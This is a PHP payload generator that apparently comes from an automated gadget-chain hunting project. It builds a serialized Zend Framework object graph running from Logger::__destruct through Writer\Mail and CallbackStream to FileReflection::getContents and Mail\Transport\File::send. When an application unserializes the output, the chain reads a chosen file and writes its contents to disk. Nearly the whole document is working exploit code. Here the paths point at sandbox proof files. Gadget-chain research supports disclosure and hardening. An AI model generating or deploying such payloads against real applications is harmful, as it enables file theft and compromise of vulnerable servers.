<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: fr-1
 * chain: Zend\Log\Logger::__destruct → Logger::__destruct -> Writer\Mail::shutdown -> implode(eventsToMail) -> CallbackStream::__toString -> FileReflection::getContents -> file_get_contents -> Mail\Transport\File::send → exh/tests/fr-1.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-1.php > payload.ser
 */

namespace Zend\Log {
#[\AllowDynamicProperties]
class Logger {
    public $priorities;
    public $writers;
    public $processors;
    public $writerPlugins;
    public $processorPlugins;
}
}

namespace Zend\Log\Writer {
#[\AllowDynamicProperties]
class Mail {
    public $eventsToMail;
    public $mail;
    public $transport;
    public $numEntriesPerPriority;
    public $subjectPrependText;
    public $filterPlugins;
    public $formatterPlugins;
    public $filters;
    public $formatter;
    public $convertWriteErrorsToExceptions;
    public $errorsToExceptionsConversionLevel;
}
}

namespace Zend\Diactoros {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Zend\Code\Reflection {
#[\AllowDynamicProperties]
class FileReflection {
    public $filePath;
    public $docComment;
    public $startLine;
    public $endLine;
    public $namespaces;
    public $uses;
    public $requiredFiles;
    public $classes;
    public $functions;
    public $contents;
}
}

namespace Zend\Mail {
#[\AllowDynamicProperties]
class Message {
    public $body;
    public $headers;
    public $encoding;
}
}

namespace Zend\Mail\Transport {
#[\AllowDynamicProperties]
class File {
    public $options;
    public $lastFile;
}

#[\AllowDynamicProperties]
class FileOptions {
    public $path;
    public $callback;
    public $__strictMode__;
}
}

namespace Zend\Json {
#[\AllowDynamicProperties]
class Expr {
    public $expression;
}
}

namespace Zend\Log\Formatter {
#[\AllowDynamicProperties]
class Simple {
    public $format;
    public $dateTimeFormat;
}
}

namespace Zend\Stdlib {
class SplPriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:0:{}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Log\\Logger'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00priorities", "\x00*\x00writers", "\x00*\x00processors", "\x00*\x00writerPlugins", "\x00*\x00processorPlugins"];
setp($v1, "priorities", [0 => "EMERG", 1 => "ALERT", 2 => "CRIT", 3 => "ERR", 4 => "WARN", 5 => "NOTICE", 6 => "INFO", 7 => "DEBUG"]);
$v12 = (new \ReflectionClass('Zend\\Log\\Writer\\Mail'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00eventsToMail", "\x00*\x00mail", "\x00*\x00transport", "\x00*\x00numEntriesPerPriority", "\x00*\x00subjectPrependText", "\x00*\x00filterPlugins", "\x00*\x00formatterPlugins", "\x00*\x00filters", "\x00*\x00formatter", "\x00*\x00convertWriteErrorsToExceptions", "\x00*\x00errorsToExceptionsConversionLevel"];
$v14 = (new \ReflectionClass('Zend\\Diactoros\\CallbackStream'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00callback"];
$v16 = (new \ReflectionClass('Zend\\Code\\Reflection\\FileReflection'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00filePath", "\x00*\x00docComment", "\x00*\x00startLine", "\x00*\x00endLine", "\x00*\x00namespaces", "\x00*\x00uses", "\x00*\x00requiredFiles", "\x00*\x00classes", "\x00*\x00functions", "\x00*\x00contents"];
setp($v16, "filePath", "/data/phpggc-hunt/projects/zendframework/exh/proof/fr-1-secret.txt");
setp($v16, "docComment", null);
setp($v16, "startLine", 1);
setp($v16, "endLine", null);
setp($v16, "namespaces", []);
setp($v16, "uses", []);
setp($v16, "requiredFiles", []);
setp($v16, "classes", []);
setp($v16, "functions", []);
setp($v16, "contents", null);
setp($v14, "callback", [0 => $v16, 1 => "getContents"]);
setp($v12, "eventsToMail", [0 => $v14]);
$v28 = (new \ReflectionClass('Zend\\Mail\\Message'))->newInstanceWithoutConstructor();
$v28->__props = ["\x00*\x00body", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v28, "body", null);
setp($v28, "headers", null);
setp($v28, "encoding", "ASCII");
setp($v12, "mail", $v28);
$v32 = (new \ReflectionClass('Zend\\Mail\\Transport\\File'))->newInstanceWithoutConstructor();
$v32->__props = ["\x00*\x00options", "\x00*\x00lastFile"];
$v33 = (new \ReflectionClass('Zend\\Mail\\Transport\\FileOptions'))->newInstanceWithoutConstructor();
$v33->__props = ["\x00*\x00path", "\x00*\x00callback", "\x00*\x00__strictMode__"];
setp($v33, "path", "/data/phpggc-hunt/projects/zendframework/exh/proof");
$v36 = (new \ReflectionClass('Zend\\Json\\Expr'))->newInstanceWithoutConstructor();
$v36->__props = ["\x00*\x00expression"];
setp($v36, "expression", "fr-1-output.eml");
setp($v33, "callback", [0 => $v36, 1 => "__toString"]);
setp($v33, "__strictMode__", true);
setp($v32, "options", $v33);
setp($v32, "lastFile", null);
setp($v12, "transport", $v32);
setp($v12, "numEntriesPerPriority", []);
setp($v12, "subjectPrependText", null);
setp($v12, "filterPlugins", null);
setp($v12, "formatterPlugins", null);
setp($v12, "filters", []);
$v46 = (new \ReflectionClass('Zend\\Log\\Formatter\\Simple'))->newInstanceWithoutConstructor();
$v46->__props = ["\x00*\x00format", "\x00*\x00dateTimeFormat"];
setp($v46, "format", "%timestamp% %priorityName% (%priority%): %message% %extra%");
setp($v46, "dateTimeFormat", "c");
setp($v12, "formatter", $v46);
setp($v12, "convertWriteErrorsToExceptions", true);
setp($v12, "errorsToExceptionsConversionLevel", 2);
setp($v1, "writers", [0 => $v12]);
$v51 = new \Zend\Stdlib\SplPriorityQueue(); // Serializable stub, data embedded in class definition
setp($v1, "processors", $v51);
setp($v1, "writerPlugins", null);
setp($v1, "processorPlugins", null);

echo hunt_ws($v1);
}
